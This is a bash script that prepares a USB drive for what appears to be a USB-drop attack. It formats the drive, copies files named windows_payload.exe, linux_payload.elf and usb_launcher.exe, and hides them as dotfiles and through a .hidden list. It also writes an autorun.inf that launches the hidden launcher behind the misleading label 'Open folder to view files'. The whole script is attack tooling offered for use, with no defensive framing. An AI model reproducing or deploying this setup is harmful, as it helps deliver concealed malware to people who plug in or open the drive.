#!/bin/bash
# Script to prepare USB drive

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

if [ -z "$1" ]; then
    echo -e "${RED}Usage: $0 /dev/sdb1${NC}"
    echo "Run 'lsblk' to find your USB device"
    exit 1
fi

USB_DEVICE="$1"
MOUNT_POINT="/mnt/usb_temp"

echo -e "${YELLOW}⚠️  WARNING: This will erase $USB_DEVICE${NC}"
echo -e "${YELLOW}Make sure this is your USB drive!${NC}"
echo ""
lsblk | grep -A 5 "$USB_DEVICE"
echo ""
read -p "Continue? (yes/no): " CONFIRM

if [ "$CONFIRM" != "yes" ]; then
    echo "Aborted"
    exit 1
fi

echo -e "${YELLOW}[1/5] Unmounting USB...${NC}"
sudo umount "$USB_DEVICE" 2>/dev/null

echo -e "${YELLOW}[2/5] Formatting USB as FAT32...${NC}"
sudo mkfs.vfat -F 32 -n "USB_DRIVE" "$USB_DEVICE"
if [ $? -ne 0 ]; then
    echo -e "${RED}Format failed${NC}"
    exit 1
fi
echo -e "${GREEN}  ✅ USB formatted${NC}"

echo -e "${YELLOW}[3/5] Mounting USB...${NC}"
sudo mkdir -p "$MOUNT_POINT"
sudo mount "$USB_DEVICE" "$MOUNT_POINT"
echo -e "${GREEN}  ✅ USB mounted${NC}"

echo -e "${YELLOW}[4/5] Copying files to USB...${NC}"
sudo cp -v output/* "$MOUNT_POINT/" 2>/dev/null

# Create hidden folders
sudo mkdir -p "$MOUNT_POINT/.System"
sudo mkdir -p "$MOUNT_POINT/.Trash"

# Hide important files
cd "$MOUNT_POINT"
sudo mv usb_launcher.exe .usb_launcher.exe 2>/dev/null
sudo mv windows_payload.exe .windows_payload.exe 2>/dev/null
sudo mv linux_payload.elf .linux_payload.elf 2>/dev/null

echo -e "${GREEN}  ✅ Files copied and hidden${NC}"

echo -e "${YELLOW}[5/5] Creating autorun files...${NC}"
# Create autorun.inf for Windows
sudo tee "$MOUNT_POINT/autorun.inf" > /dev/null << 'EOF'
[AutoRun]
open=.usb_launcher.exe
action=Open folder to view files
shell\open\command=.usb_launcher.exe
UseAutoPlay=1
EOF

# Create .hidden file for macOS/Linux
sudo tee "$MOUNT_POINT/.hidden" > /dev/null << 'EOF'
.usb_launcher.exe
.windows_payload.exe
.linux_payload.elf
EOF

# Make all files hidden on Linux
sudo mv autorun.inf .autorun.inf 2>/dev/null

echo -e "${GREEN}  ✅ Autorun files created${NC}"

echo -e "${YELLOW}Syncing...${NC}"
sync

echo -e "${YELLOW}Unmounting...${NC}"
cd ~
sudo umount "$MOUNT_POINT"

echo -e "${GREEN}"
echo "╔══════════════════════════════════════════╗"
echo "║   USB DRIVE READY!                       ║"
echo "║   Safely remove and test on your systems ║"
echo "╚══════════════════════════════════════════╝"
echo -e "${NC}"
lsblk | grep -A 3 "$USB_DEVICE"